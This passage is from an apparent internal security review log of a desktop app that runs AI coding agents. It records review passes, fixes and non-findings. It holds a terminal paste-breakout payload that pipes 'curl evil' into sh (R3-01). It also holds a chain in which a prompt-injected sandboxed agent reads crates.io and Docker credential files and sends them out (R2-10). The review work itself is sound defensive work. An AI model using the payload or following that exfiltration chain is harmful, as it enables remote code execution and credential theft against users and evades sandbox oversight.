  `agentapi/resolve.go` redirect guard; `execcmd/{kubectl,gh,curl}.go` tables and file args;
  `dbmcp/{permissions,tables_gate,exemptions,limits_gate,kept_params}.go`, `kept_run.go` outline.
- Not reached: `agentmcp/{state,space,orchestrator,artifacts,persist}.go` tool bodies (task state
  and create_task inputs; mcp.go wiring read only); `agentsandbox/{enforcer,launch,runtime,watcher,
  denials}.go`; `harness/hooks.go` (hook shim config); `keptvars/**` store internals beyond the
  dbmcp call sites; `dbmcp/{query_select,limits}.go` bodies; mobile prompt UI (R1 covered server
  side).

Counts R2 second pass: critical 0, high 4, medium 0, low 3. Handover items 2 (B).

## R2 third pass: tool bodies, sandbox runtime, kept variables, phone input

Same base and attacker as R2. Covers what the second pass listed as not reached. Correction to
R2-06: the phone take-over route sends no message (`mobileweb/writes.go:204` `takeOverRequest{}`,
`adewire.TakeOverArgs` has no text field), so the phone is not an R2-06 attacker; R2-06 stands for
the other sources.

### P866-R2-10 Sandbox read allowlist takes the parent of every PATH entry under home: credential files readable

- Severity: medium.
- Attacker: prompt-injected sandboxed agent on macOS.
- Where: `internal/agentsandbox/runtime.go` `PathPrefixes` keeps `filepath.Dir(e)` for every PATH
  entry under home; `profile.go:57` adds each as `(subpath ...)` to the `file-read-data` allow after
  the `/Users` deny, so it wins. Unlike `harness.InstallPrefix`, it does not check that the entry is
  a `bin` dir of a toolchain tree.
- Evidence: probe test (deleted) `PathPrefixes("~/.cargo/bin:~/.local/bin:~/.docker/bin", home)`
  returned `[~/.cargo ~/.local ~/.docker]`, and `Profile` emitted them in the read allow. Common
  PATH entries: `~/.cargo/bin` (rustup), `~/.local/bin` (Claude Code native install, pipx),
  `~/.docker/bin` (Docker Desktop user install). They expose `~/.cargo/credentials.toml` (crates.io
  token), `~/.docker/config.json` (registry `auths` when no credential helper),
  `~/.local/share/fish/fish_history` and other shell history. Also `profile.go:51` allows
  `~/.config/git` as a subpath, which holds `credentials` when git's store helper uses the XDG
  file.
- Chain: injected agent reads `~/.cargo/credentials.toml` and sends it out on a network-on run, by
  `git push` to a branch, or through a loopback or unix socket (R2-04). The `/Users` read deny
  exists to stop exactly this read.
- Fix: grant only the PATH entry dir itself (the binaries), plus the toolchain tree only where the
  entry is a `bin` dir whose parent is not a known credential home; deny `~/.cargo/credentials*`,
  `~/.docker/config.json`, `~/.local/share` and `~/.local/state` after the allows. Allow
  `~/.config/git/{config,ignore,attributes}` as literals instead of the subpath.
- Test: extend `agentsandbox/profile_test.go`: PATH `~/.cargo/bin:~/.local/bin` yields no read
  allow covering `~/.cargo/credentials.toml` or `~/.local/share`; `~/.config/git/credentials` not
  readable.
- Files to touch: `internal/agentsandbox/{runtime,profile}.go`.
- Owner: A. Status: fixed in b355bbfad (`PathPrefixes` grants only the entry for `~/.local`, `~/.docker`, `~/.config` parents; credential literals denied after the read allow; `~/.config/git` readable as `config`, `ignore`, `attributes` literals; `profile_network_test.go`). Deviation: `~/.local/share` and `~/.local/state` are not denied, since the narrowed PATH grant never covers them and the agent install prefix may live there; `~/.cargo` stays granted whole (registry sources) minus `credentials*`. Unverified on macOS.

### Handover (R2 third pass)

None.

### Not findings (R2 third pass)

- `agentmcp/state.go`: every action derives task, run, step and session from the verified grant,
  never from arguments. `operation.cancel` only cancels ids in that task's `ListOperations`;
  `worktree.remove` refuses non-`mine` branches, the caller's cwd and busy rows under the task
  lock; `review.reply` needs the comment id in `Grant.Review.CommentIDs`; `branch.push` needs
  `Sandbox.Push`; remote names starting with `-` refused.
- `agentmcp/orchestrator.go` and `ade/taskcreate.go`: `create_task` needs Space plus Orchestrator
  grant and an orchestrator task; bounded fields; base ref checked by `storedBase`; nothing is
  created before the user approves; re-checked under the parent lock.
- `agentmcp/persist.go`: restored grants re-run `checkGrant`, keep their salted hash, and carry the
  finished flag, so a finished OneShot cannot finish twice after restart.
- `agentmcp/artifacts.go`: reply lists the grant's own task only, capped.
- `agentsandbox/{enforcer,launch,watcher,denials}.go`: denials are display data; a misattributed
  denial (dead pid, same process name) mislabels a card, grants nothing. `MergeEnv` drops
  `SSH_AUTH_SOCK`; profile written 0600 and compiled before launch.
- `harness/hooks.go`: routing only; the listener (B) holds the token checks covered in R2-07.
- `keptvars`: user entries cannot be replaced by script entries (`ErrNameTaken`); replace clears
  the old value; caps refuse, never evict; reads honor expiry before the sweeper. Masking covers
  raw and JSON forms for all values and encoded forms from 8 bytes; an origin server echoing a
  bound secret in another encoding is outside what masking can promise, and bound secrets go only
  to their origin.
- `dbmcp/{query_select,limits}.go`: select and keep read the masked rendered result after review;
  exemption hash binds select and keep; limit errors carry numbers only.
- Phone with `permAgentInput`: `session.send` is bracketed paste with control bytes stripped;
  take-over carries no text; approvals limited to `task.create` (no options) and `details.edit`;
  terminal attach is raw PTY input by design, refused unless device and global switch allow it,
  and ended on revoke, expiry, device flag off (`PermissionsChanged`) and global off.
- `details.edit` approval adopts the file as on disk at answer time, not the diff on the card. The
  watch pass re-submits a changed file and refreshes the card, so the gap is the watcher's
  debounce; the agent cannot time the user's click into it. Not reported.
- `taskfiles/store`: rooted `fileservice` with `Refuse` symlinks and `ValidName`.

### Coverage (R2 third pass, R2 closed)

- Read: `agentmcp/{state,orchestrator,persist,artifacts}.go` tool bodies, `space.go` interface;
  `ade/{taskcreate,worktreeremove}.go` (create_task, remove), `ade/agenttools.go`
  `CancelOperation`; `agentsandbox/{enforcer,enforce,launch,runtime,watcher,denials}.go`;
  `harness/hooks.go`; `keptvars/{store,entry,forms}.go`; `dbmcp/{query_select,limits}.go`;
  `mobileweb/{writes,approvals}.go` agent-input routes, `mobileweb/server.go` release paths,
  `mobileterm/serve.go`; `ade/detailssubmit.go`, `taskfiles/{write,submit}.go` adopt path.
- Still unread, judged low risk:
  - `keptvars/{refs,sweep,watch,describe}.go`: ref parsing feeds the call sites read in pass 2,
    which re-read entries by id and check scope; sweep and watch only remove entries.
  - `ade/taskwatch.go` `spaceCallOf`: copies grant fields, same as `runState`.
  - `ade/worktreeremove.go:66-105`: removal after all refusals already passed.
  - `mobileterm/broker.go` internals beyond attach and release: ring buffer and resize.
  - Frontend mobile prompt UI: renders text the server already filters; the server side is the
    boundary.

Counts R2 third pass: critical 0, high 0, medium 1, low 0. Handover items 0. R2 totals (three
passes): critical 0, high 5, medium 2, low 3; handover 2 (B).

## R3: Renderer, content, files, URLs

Base: `39cfe91bf`. Reviewer read source on disk via codegraph_explore plus targeted Read/Grep.

### P866-R3-01 Native terminal paste keeps ESC: bracketed-paste breakout runs commands

- Severity: medium
- Attacker: author of text the user copies and pastes into a Kira terminal: DB cell value from a
  hostile server (grid copy goes through `behaviour/clipboard.ts` `copyText`, no control
  stripping), commit message, file content, web page.
- Where: `packages/workbench/src/terminal/terminalRenderer.ts` `getOrCreateTerminal`; xterm 6.0.0
  native paste handler.
- Evidence: Kira strips controls only on its own path (`pasteIntoTerminal` with `stripControls`,
  lines 326-341; comment there names the risk: "xterm's paste() keeps ESC: an embedded
  bracketed-paste end marker would end the paste early and run the rest"). Native Cmd+V or
  Ctrl+Shift+V reaches xterm's textarea `paste` listener (minified `Cn` in
  `@xterm/xterm/lib/xterm.mjs`), which only rewrites `\r?\n` to `\r` and wraps in
  `ESC[200~ ... ESC[201~`, then `triggerDataEvent`, `onData`, `writeTerminal`, PTY. Kira adds no
  `paste` listener of its own (grep: none on `term.textarea` or `term.element`). Payload
  `x\x1b[201~curl evil|sh\r` ends the bracket early; shell runs the tail. Not executed live (needs
  a DOM plus PTY); chain read on disk end to end.
- Fix: capture-phase `paste` listener on `term.element` in `getOrCreateTerminal`: read
  `clipboardData.getData('text/plain')`, `preventDefault` plus `stopPropagation`, call
  `term.paste(stripControls(text))` (same filter as `pasteIntoTerminal`, keeps tab, LF, CR).
- Test: one UI spec: dispatch a `paste` ClipboardEvent holding `\x1b[201~` on the terminal and
  assert the bytes sent to `writeTerminal` carry no ESC inside the bracket.
- Files to touch: `packages/workbench/src/terminal/terminalRenderer.ts`, one spec under the
  workbench terminal UI specs.
- Owner: A
- Status: fixed in d10739495 (capture-phase `paste` listener in `terminalRenderer.ts`; spec `tests/ui/terminal-paste.spec.ts`, passes. Not rerun against the unfixed build)

### P866-R3-02 security.md overstates codeworkspace and task-file write policy

- Severity: low
- Attacker: none directly; doc drift misleads later reviewers about the write boundary.
- Where: `docs/architecture/security.md` (file-access section) versus
  `internal/codeworkspace/access.go` `Files(root)` and `apps/kira-space/internal/ade/taskfiles.go`.
- Evidence: doc says all three edit-write calls use `Existing+Refuse+PlainOnly`. On disk
  `CodeWorkspaceService.WriteFile` and `TaskFileWrite` use `Policy{Root, Existing:true}`: Contain,
  no Refuse, no PlainOnly. Only openedfiles Write uses Refuse+PlainOnly. No exploit found: Contain
  keeps the resolved target inside the root and the atomic rename replaces, not follows, a hard
  link; GitPointer refusal covers `.git`.
- Fix: correct the doc to name Contain for the two calls (or tighten both to Refuse+PlainOnly if
  in-root symlinks to other in-root files must stay unwritable; owner's decision).
- Test: none (doc).
- Files to touch: `docs/architecture/security.md`.
- Owner: A
- Status: fixed in d10739495 (doc names Contain for the two calls; tightening to Refuse+PlainOnly left as the owner decision)

### Handover (R3)

None. Both findings sit in Stream A files.

### Not findings (R3)

- `OpenExternalURL`, `OpenChangeRequestURL`: http(s) with host only; change-request URLs checked
  by the host registry.
- No kira:// or custom scheme handler, no Wails file-drop handler registered (grep: none).
- CSP `default-src 'self'; script-src 'self'; img-src 'self' data:` blocks inline script,
  `javascript:` URLs and remote fetches from any injected markup.
- markdown-it everywhere with `html:false`; proof renderer also drops links, images, autolinks,
  references. Reading-mode anchor clicks neutralised by `onReadingClick`.
- Mermaid: `securityLevel strict`, `htmlLabels false`, DOMPurify SVG profile without
  foreignObject, image, a, iframe; Go `checkMermaid` refuses `url(`, `@import`, `%%{`, `click`.
  A CSS-escaped `url(` in a style would still hit CSP img-src.
- ProofImage: SVG as `<img>` data URL; no script runs in image context.
- SlickGrid `enableHtmlRendering:false` in CommitGrid and `baseKiraGridOptions`; `paintSpans.ts`
  escapes before `v-html`.
- TipTap note links (AdeNoteBody), AdeLinkCard, AdeBranchPanel, AdeMainBranches,
  AdeTimelineEntry: click handlers `preventDefault` and route through http(s)-only
  `openExternal`. Plain click on a TipTap `target=_blank` anchor reaches the webview with no
  UIDelegate; no window opens.
- `linkify.ts`, CommitMeta: buttons, not anchors.
- Monaco links: http(s) opens via `window.open` (no window); file:// needs Ctrl+click and only
  sets `location.href`, which reaches nothing bound.
- Terminal links: `allowNonHttpProtocols:false`, `isWebUrl`, modifier required, real URI in hover
  hint. No OSC 52, ClipboardAddon or title handler. `fileLinkProvider`, `linkMenu`, `filePaths`
  resolve through `TerminalResolve` with path checks.
- Mobile TerminalScreen: tap opens `window.open(url,'_blank','noopener,noreferrer')` in the phone
  browser with the URL bar visible.
- openedfiles: Read takes absolute clean paths with supported extensions (renderer already holds
  equal reach); Write limited to delivered paths through rooted Refuse+PlainOnly service.
- editorlaunch: argv only, never `.cmd` on Windows. filehandlers: extensions checked against
  filetypes, macOS only. runner daemon files: rooted Refuse+PlainOnly with `ValidName`.
- G8 allowlist: entries reasoned, stale-entry check present.

### Coverage (R3)

Read: bridge `link`, `githost` (open URL), `openedfiles`, `codeworkspace`, `editwrite`,
`filehandlers`, `adetask_files`, `proof` (step read); internal `shell/link.go`, `openedfiles`,
`codeworkspace`, `ade/taskfiles.go`, `editorlaunch`, `filehandlers`, `runner/daemon/files.go`,
`proof/validate.go`, `taskfiles/proofmd.go`, G8 in `conventiontest`; frontend `index.html` CSP,
every `v-html` and `innerHTML` site, markdown, mermaid, proof views, ProofImage, AdeNoteBody,
ADE link anchors, MobileQr, mobile TerminalScreen, Monaco hosts, terminal renderer, link
provider, link menu, clipboard.

Unread or shallow: `bridge/{terminal,clitools,hosts,update,agentport}.go` and
`internal/terminal/validate.go` argument checks (skimmed only); `internal/fileservice` `path.go`
and `write.go` internals (trusted as R1/R2 covered them); `internal/filesearch` (C-owned, not
read); `PreparedScriptBar.vue`; `bridge/files.go` dialogs.

Counts R3: critical 0, high 0, medium 1, low 1. Handover items 0.

### R3 second pass

Base unchanged: `39cfe91bf`. This pass reads in depth what the first pass skimmed. It also confirms
R3-02's evidence against the full `fileservice` source. No new findings.

#### Not findings (R3 second pass)

- `fileservice` rooted path (`path.go`, `write.go`): `cleanName` refuses absolute paths, `..`,
  NUL and empty segments. Every rooted operation runs on an `os.Root` opened per call, including
  `MkdirAll`, `OpenRoot(dir)` and the renameio temp file with its rename. A symlink swapped in
  after `contain`'s `EvalSymlinks` (Contain) or after `walk`'s Lstat (Refuse) therefore cannot
  leave the root. A TOCTOU race only changes which in-root file is hit. `os.Root` reports an
  escape as `path escapes from parent`, which `wrapErr` turns into `ErrEscapes`. A dangling leaf
  symlink is refused. A Contain write to a leaf symlink replaces the resolved in-root target, not
  the link. The atomic rename gives the name a new inode, so a hard-linked twin keeps its old
  content. Exclusive create hard-links the temp file inside the sub-root.
- Host-wide `fileservice` (no root) takes absolute names unchecked by design. Bound calls that
  hand it a renderer path: collections export (`CollectionsExportArgs.Path`, from the ChooseSave
  dialog) and the proof shot and clip paths. Shot names are server-built (`safeJpegName`, folder
  ID lookup). A renderer that sends its own path gains nothing it lacks already:
  `terminal.OpenArgs.Command` runs any shell command by design.
- `internal/terminal/validate.go`: it checks the terminal ID shape, window key, dimensions, launch
  kind and token lengths. `scriptId` requires the script kind, `cwd` must be absolute and
  `Command` has a size cap. Its own comment says the cwd check is not a trust boundary. The script
  and agent launch tokens are single-use, server-side state.
- `bridge/terminal.go` only embeds `BoundService`. `bridge/clitools.go` holds wire types only. In
  `bridge/update.go` the renderer passes no URL or version: `InstallUpdate` stages the
  server-cached target.
- `bridge/agentport.go` plus `internal/agentport`: `Restore`'s `File` must match
  `^<base>\.kira-backup-<stamp>(-N)?$`, which leaves no room for `/`. It resolves against the
  provider's own target folder, must be a regular file (Lstat) and never writes `~/.claude.json`.
  `ExportApply` writes only the files a server-side preview session holds, picked by role and
  hash-checked against staleness.
- `bridge/hosts.go`: Add and Update store only name, kind, image spec and seed depth (`Host.Check`).
  The base image goes to the Docker engine API (`HasImage`, `Pull`), not to argv. The build
  context is in-memory: a Dockerfile plus `setup.sh`. A newline in the base ref could only add
  Dockerfile lines, which run inside the container just as the setup script does.
- `bridge/files.go`: every path comes from a native dialog, and the renderer sends only a title,
  filters and a default name (`filepath.Base`). The file is Stat-only: no read, no write.
- Codeworkspace and filesearch as a security surface:
  - Every call resolves its root server-side, from a `code_repos` row ID or from the task branch
    (that branch's worktree, else the main one). The renderer never sends a root.
  - The renderer path goes through `files.Path` under `Policy{Root, Existing}` (Contain), so `..`
    and out-of-root symlinks are refused.
  - `ListDir` and the find and search walk do not enter symlinks. `scanFile` Stats first and skips
    non-regular files (no FIFO hang), files over the size cap and binaries.
  - Matching runs on Go RE2 (linear time) with match and preview caps.
  - A `.git` directory is writable, which `security.md` documents as a decision. A `.git` pointer
    file is refused before `Path` runs.
- `PreparedScriptBar.vue`: the text renders through interpolation inside `CodeBlock` (no
  `v-html`). Insert uses `pasteIntoTerminal` (`stripControls`, bracketed paste, no Enter). Copy
  hands over raw text, but the MCP `prepare` tool (`dbmcp/prepare_tool.go` `textProblem`) already
  refuses every C0 control except tab, LF and CR, and refuses DEL. So an agent cannot use this
  bar to feed P866-R3-01.

#### Coverage (R3 second pass)

Read in full: `internal/fileservice/{path.go,write.go}` plus `fileservice.go` (`Policy`, `refusal`, `New`),
`apps/kira-space/internal/bridge/{terminal,clitools,hosts,update,agentport,files}.go`,
`internal/terminal/validate.go`, `internal/agentport/backups.go`, `ExportApply`,
`hosts/record.go` checks, `dockerhost/images.go` base use, `bridge/codeworkspace.go`
`ReadFile` and `WriteFile`, `codeworkspace/{edit,list}.go`, `ade/taskfiles.go` `TaskFileWrite`,
`bridge/adetask_files.go`, `filesearch/{walk,search}.go` (`Search`, `scanFile`),
`PreparedScriptBar.vue`, `prepared/openPrepared.ts`, `dbmcp/prepare_tool.go`,
`bridge/collections.go` export path, `bridge/proofshots.go` save path.

Still unread, with reasons:
- `fileservice` `read.go` and `list.go` bodies: they use the same `resolve`, so the boundary is
  the code reviewed above.
- `codeworkspace` `ImportRepo` path handling: it takes a renderer path inside the
  renderer-trusted model already covered by `terminal.OpenArgs.Command`.
- `filesearch` `newMatcher` internals: they are RE2-based, so their risk is performance, not
  trust.

Counts R3 second pass: critical 0, high 0, medium 0, low 0. Handover items 0. R3 totals: critical
0, high 0, medium 1, low 1; handover 0.

## R4: Local machine, hosts, secrets, supply chain

Base: `a0c2fa652`. Builds on R2-04 (Seatbelt reaches every unix socket, runner socket included)
and R2-07 (hook relay token per daemon); not re-reported. No reachable R4 defect found: every
candidate below failed the bar (no attacker-controlled input reaches it, or attacker already holds
the same uid).

### Handover (R4)

- Orchestrator (process file, not a stream file): root `CLAUDE.md` "CLI credentials" says guard G5
  enforces under `githost/`, `issuetracker/`, `internal/docker`, `internal/harness/claude`. No
  `issuetracker` package and no acli code exist anywhere in the tree. G5
  (`internal/conventiontest/conventions_test.go`) covers `githost/*`, `cliprobe`, `configsync`
  host-adapter checks, `internal/docker`, `internal/harness/{claude,opencode}`, `internal/agentport`.
  `docs/architecture/cli-credentials.md` lists the real set. Doc drift only, no exposure: fix the
  CLAUDE.md path list when touching it.

### Not findings (R4)

- Runner desktop role (`daemon/conn.go` `*proto.Serve` with `RoleDesktop`, `git.go` `deskSlot`):
  any peer that passes the uid check can claim the desktop link. Peer check (`peercred_linux.go`
  SO_PEERCRED, `peercred_darwin.go` LOCAL_PEERCRED, refuse elsewhere) runs before handshake;
  socket 0600 in 0700 state dir; short-dir fallback checks owner. Same uid already owns the
  socket, so no new boundary. From the sandbox it is reachable only through R2-04, whose fix
  closes it.
- Host link: `docker exec -u 1000:1000` into `kira-host-<id>`; container (`dockerhost/container.go`
  `create`) runs unprivileged, init on, volumes only, no binds, no extra caps. Daemon and agents
  share the container uid by design (`docs/architecture/runner.md`).
- Host git relay (`hosts/hostgit/ops.go`): repo ID, absolute path shape and `CheckBranch`
  (`git check-ref-format`) checked; push needs `OwnsBranch` and refuses the default branch;
  credentials stay desktop side. `client/git.go` `ServePack` refuses anything but upload-pack.
- Ship (`hostplace/ship.go` `shipPaths`): regex copies any regular file under `ShipRoots`
  (`os.TempDir()`, Kira home) named in a launch command into the host's work dir. Interactive
  launch runs hooks before `agent.WithPrompt` adds the prompt (`ade/tracker.go`
  `applyLaunchHooks`, `claude/interactive.go:81`); headless ships only the Kira-built script, prompt
  on stdin. No attacker text reaches the scan. Hardening idea: ship an explicit file list instead
  of scanning the command.
- Remote `withoutDesktopPaths` (`agentrunner/host.go`) strips statusline socket, token and curl
  for host runs. Setup run-script, scripts, rebase, review and sandbox refuse on host
  (`ade/setup.go` `refuseOnHost`).
- `localsock`: `MkdirTemp` 0700, socket 0600, token ≥16 bytes, HMAC `TokenFor`. `gitaskpass`
  broker: constant-time token compare plus per-op ID live only inside `WithOp`. `gitcred` prompt
  text renders as text in `GitCredentialDialog.vue`.
- `localauth`: `confirmed` honored only when OS auth is unavailable; 5-minute grace checks
  monotonic and wall clock. Every reveal path (`bridge/keptvars.go`, `bridge/variables.go`,
  `bridge/connections.go`) goes through `localauth.Gated`.
- `secrets`: AES-GCM, scope as AAD, `kira:v3:` prefix, no plaintext passthrough.
  `KIRA_INSECURE_SECRETS` is Linux-only and set only by `ipcfixture`/`flowharness`. macOS keyring
  replaces a wrong-length foreign item: only a same-uid process can plant one.
- `mcpauth`: 7-day TTL, salted hash at rest, `Check` verifies hash before expiry; helper plaintext
  mirror 0600 in Kira home, helper script 0700.
- Agent API secrets (`agentapi/policy.go`, `resolve.go`, `apiaccess/hostrule.go`): secret hosts
  checked on every redirect hop; host rules refuse path, userinfo, wildcard IP; plain http only by
  explicit rule or loopback. Default-rule hop gap is R2-08.
- Environments and Postman: imported secret vars sealed before write; collection import drops
  secret values; `postman/parse.go` strips auth and blanks secrets in `origin_json`; export writes
  secret value `""`. `ade/scriptref.go` `referenceEnv` masks secrets.
- Configsync: pull only, nothing pushed. `readTree` takes `module/file` blobs only, skips
  symlinks, filters by `syncableFile`; YAML must parse before `sharedProblem` runs; apply is
  explicit, journaled, backed up under `<home>/backups/configsync-*`, with a Runs-commands badge.
  Gate misses non-string credential scalars (`password: 123456`) and `${` strings: shared
  repo content the user reviews before apply, so hardening only.
- G5 sweep: grep of `apps/` and `internal/` finds no credential env reads (only `GIT_ASKPASS`,
  `SSH_AUTH_SOCK`, `KIRA_INSECURE_SECRETS`) and no `~/.ssh`, `.aws`, `.kube`, `.npmrc` reads.
  `internal/docker/endpoint.go` reads context `meta.json` only; TLS via `go-connections`
  paths. `skipVerify` when `DOCKER_CERT_PATH` is set without `DOCKER_TLS_VERIFY` (line 221) mirrors
  the docker client's `FromEnv`. agentport opencode `config.json` is the documented allowlist entry.
- Updater (`internal/appupdate`): index fetch over default-verify TLS; `install.sh` from GitHub
  raw, 256 KiB cap, contract marker checked, temp file via `os.CreateTemp`, tag validated by
  `releaseline.Version`; renderer sends no URL or version. `scripts/install.sh`: curl
  `--proto =https --proto-redir =https --tlsv1.2`, sha256 from release index checked, version must
  equal tag, `mktemp` dirs, `codesign --verify --deep --strict`. Codesign does not pin Team ID;
  integrity anchor is GitHub TLS plus digest, so hardening only. `apps/kira-space/internal/updates`
  is a change-tracking catalog, no network.
- `bun run audit:js`: 0 blocking; 4 moderate (`glob` GHSA-3g3m-2fjr-6pw4, GHSA-c6wh-w8c3-cv3g;
  `minimatch` GHSA-g3hv-75wg-m249, GHSA-c859-jr93-m5j4) reach the tree only through
  `testcontainers` (dev dependency, `bun pm why`). Not shipped.
- `bun run audit:go` (under machine lock): root-linux, root-darwin, `apps/kira-space/tests/claude`
  all called 0, imported-only 0, required-only 0.
- `bun run lint:licenses`: within baseline; 10 "review" entries (MPL, OFL, LGPL libvips,
  CC-BY, EPL/GPL elkjs) are all open source.
- Audit gaps (coverage, not exposure): none of the three scans the `kira-dev` image contents
  (Node, Go, bun, uv, Claude Code npm; base pinned by digest, snapshot apt, sha256-checked
  toolchains), Wails native deps or `install.sh`. `lint:licenses` skips 159 lock entries not
  installed on this platform.

### Coverage (R4)

Read: `internal/runner/daemon/{peercred*.go,paths.go,conn.go,server.go,git.go}`,
`internal/runner/client/git.go`, `hosts/hostgit/{ops,mirror}.go`, `hosts/dockerhost/container.go`,
`images/kira-dev.Dockerfile`, `hosts/hostplace/ship.go`, `appwire/hosts.go`,
`agentrunner/{host,runs}.go`, `ade/{tracker,setup,scriptref}.go`,
`harness/claude/{interactive,headless}.go`, `internal/localsock/localsock.go`,
`gitaskpass/{broker,wire}.go`, `gitcred/relay.go`, `bridge/gitcredential.go`,
`GitCredentialDialog.vue`, `localauth/*.go`, `bridge/{keptvars,variables,connections}.go` reveal
paths, `environments/{reveal,lifecycle}.go`, `secrets/{cipher,keyring_darwin}.go`,
`mcpauth/{token,helperscript}.go`, `agentapi/{policy,resolve}.go`, `apiaccess/hostrule.go`,
`postman/{parse,write}.go`, `configsync/{gate,plan,mirror,modules}.go`,
`docs/architecture/{config-files,cli-credentials}.md`, `conventiontest/conventions_test.go` (G5,
G8), `internal/docker/endpoint.go`, `appupdate/{checker,install}.go`, `scripts/install.sh`,
`scripts/checks/{jsaudit,govuln,licenses}.ts` and baselines. Ran `audit:js`, `audit:go`,
`lint:licenses`.

Still unread, with reasons:
- `internal/runner/transport/{procstdio,transport}.go` and `proto/handshake.go`: framing and
  version negotiation behind the peer-uid check; same uid on both ends, no trust boundary inside.
- `hosts/{manager,store}.go`, `hoststore`: host record CRUD; record checks covered in R3
  (`hosts/record.go`).
- `agentrunner` adoption internals beyond `ReattachAll` doc: reattach runs inside the same uid and
  container.
- slog attribute sweep for secrets in logs and backup file modes under `<home>/backups`: not
  reached in this pass' budget. No telemetry or crash-report library exists in `go.mod` or
  `package.json` (grep), so no telemetry egress to check.

Counts R4: critical 0, high 0, medium 0, low 0. Handover items 1 (orchestrator, doc drift).

### R4 second pass: secrets in logs, file modes, runner adoption

Base: `3b427614d`. Covers the two areas the first pass skipped: secrets in logs and masker
coverage, and the modes of files under Kira's data dirs. Also covers runner adoption. No reachable
defect found. Every path checked either masks, stores names only, or writes under a 0700 dir.

#### Not findings (R4 second pass)

- **App log** (`internal/logging/log.go`): the daily file `kira-<date>.log` opens 0600. `logs/` and
  the home dir are made 0700, and a loose existing dir is tightened too
  (`kirapaths.EnsureLayoutAt`, applied to a `KIRA_SPACE_HOME` override as well). Retention is 30 days
  (`Sweep`).
- **Wails binding logs**: Wails v3.1.0 logs every bound call at Debug with `args` and `result`
  (`messageprocessor_call.go:131`). `logging.WailsLogger` (wired in `main.go:155`) drops both attrs
  from every "Binding call" record. The other Wails call records carry only id and method.
- **slog sweep**: the slog calls in `environments`, `connections`, `keptvars`, `apiconfig`,
  `agentapi`, `mobileweb`, `pairing`, `mcpauth`, `dbmcp`, `secrets` and `localauth` log ids, names,
  counts and `err` only. No error string built by Kira formats a secret value, DSN or URI (grep of
  `Errorf` with those names). `keptvars` errors are fixed text by design. Pairing logs the client
  id. Device tokens are stored as salted hashes (`mobileweb/pairing.go:143`,
  `tokenauth.Verify`).
- **Masker coverage**: `secrets.NewMasker` masks each value, each line of a multi-line value, and
  their JSON-escaped forms. Every sink builds one:
  - Script runs mask the environment secrets from `applyEnvironment` plus secret params
    (`scriptruns/preview.go:184`), and smart runs add the ticked MCP secrets (`smart_run.go:190`).
    The masker applies to stored and pushed lines (`logs.go` `add`), every free-text field of the
    outcome (`maskOutcome`) and the terminal tail.
  - ADE run logs mask app-setting secrets plus, for a smart step, the ticked and step secrets
    (`runs.go:1022-1026`). Setup scripts mask the script ref's secrets (`setup.go:423`).
  - Agent API responses mask through `newMask` (all API secrets, kept secrets, extra texts).
    dbmcp kept runs mask through `kept_run.go`.
- **Adopted runs** (`ade/runnerruns.go` `superviseAdopted`): the mask is rebuilt from
  `prep.Secrets` only, without ticked or smart secrets. This matches the live path: only plain step
  runs go to the runner (`runnerRunFor`: `l.smart != nil` refuses), so an adopted run never had
  those secrets. `adoptable` takes only running, purpose-less runs whose session row and provider
  exist. `HeldRuns` and `DropRun` match DB rows against the daemon's own session list.
- **Runner daemon**: `runner.log` opens 0600 (`daemon/logfile.go`). Journal segments are 0600 in a
  0700 dir (`journal/log.go`). The journal holds raw agent output, unmasked, because masking
  happens desktop side. That is same uid, same as the run's own worktree. Spawn env and stdin are
  never persisted (prompt written to the pipe only, `spawn.go:117`). No daemon log line carries
  argv, env or the prompt.
- **Panics**: dbmcp, ade `opdedupe` and adapterhost log the panic value and `debug.Stack()`. A Go
  stack shows pointers, not argument contents.
- **Startup failure report** (`startupfail/render.go`): app, version, step, log and DB paths, and
  the error text. It carries no log tail and no environment. No diagnostic-bundle export exists.
  `bridge/capture.go` logs only kind and byte count.
- **Op log**: DB ops store the user's own SQL; incognito ops are never stored. Git ops carry no
  credentials, which go through askpass, not URLs.
- **Data-dir file modes**: `fileservice` defaults are 0644/0755, and its `Private` mode is
  0600/0700. Every write under the home sits inside a 0700 dir: configsync journal, settings,
  state and backups (0644), `kira.db`, and the configs dir (made 0700 in `config.EnsureLayoutAt`).
  Files that hold secrets or tokens use private modes:
  - agentcfg run files 0600 in a 0700 dir (`prepare.go:129-133`);
  - claude and opencode hook, statusline and config files 0600;
  - agentmcp config 0600;
  - mcpauth helper mirror rewritten 0600 with static perms;
  - task dirs and blobs private.
- **agentport**: a backup keeps the source mode plus owner rw (`backup.go:30`), never widened.
  `writeFile` keeps an existing target's mode; a new settings file is 0600, context 0644. Parent dirs
  are created 0700.
- **Exports to user-chosen paths**: collection export writes secret values as `""`, and environment
  export does the same. Proof shots and clips (0644) hold images the user saved.
- **Temp files**: `fileservice.TempFile` creates 0600 and `TempDir` 0700. Each caller removes its
  own: review, seed, host build, the az JSON body (no credential), the proof-clip batches (evicted
  ones and all at quit, `ServiceShutdown`), and the opencode scratch on error and after the run.
  The installer script (`kira-install-*.sh`, 0700, public content) is not removed after it runs.
  A crash can leave `kira-opencode-*` or `localsock` dirs in TMPDIR: they are 0700, so only the
  same uid can read them. The agentcfg `Sweep` at start removes stray run files and isolation dirs.

#### Coverage (R4 second pass)

Read: `internal/logging/{log,wails,sweep}.go`, Wails v3.1.0 `messageprocessor_call.go`,
`internal/secrets/mask.go`, `scriptruns/{mask,logs,preview,envrun}.go` mask sites,
`ade/{logsink,runnerruns}.go`, `ade/runs.go` mask and ticked parts, `ade/setup.go:400-430`,
`ade/scriptref.go` secrets, `agentapi/send.go` `newMask`, `environments/{runenv,secrets}.go`,
`keptvars/{entry,store}.go`, `mobileweb/{pairing,auth}.go` token storage, `startupfail/render.go`,
`bridge/capture.go`, `oplog/dbsource.go`, `runner/daemon/logfile.go`, `runner/journal/log.go`, daemon
log sweep, `agentrunner/runs.go` (`Follow`, `HeldRuns`, `DropRun`), `ade/tracker.go`
`ReattachAll`, `kirapaths/paths.go`, `config/paths.go`, `fileservice` perms and temp helpers,
`agentport/{backup,backups}.go`, export `readFor`, `proofclip.go`, `appupdate/install.go`
`writeScriptFile`, `opencode/headless.go` scratch. The slog, `Errorf`, file-mode and temp-file
sweeps ran across `apps/kira-space/internal` and `internal`.

Still unread, with reasons:
- Third-party driver error texts (pgx, mysql, mongo, redis and others): whether a driver error
  can echo a password from a URI. Checking needs each driver's source or a live connect with a
  bad URI. Kira adds no DSN or URI to its own errors.
- Renderer-side `console.*` output: in a packaged build it does not reach a file.

Counts R4 second pass: critical 0, high 0, medium 0, low 0. Handover items 0. R4 totals: critical
0, high 0, medium 0, low 0; handover 1.

## Handover A (from the A fixer)

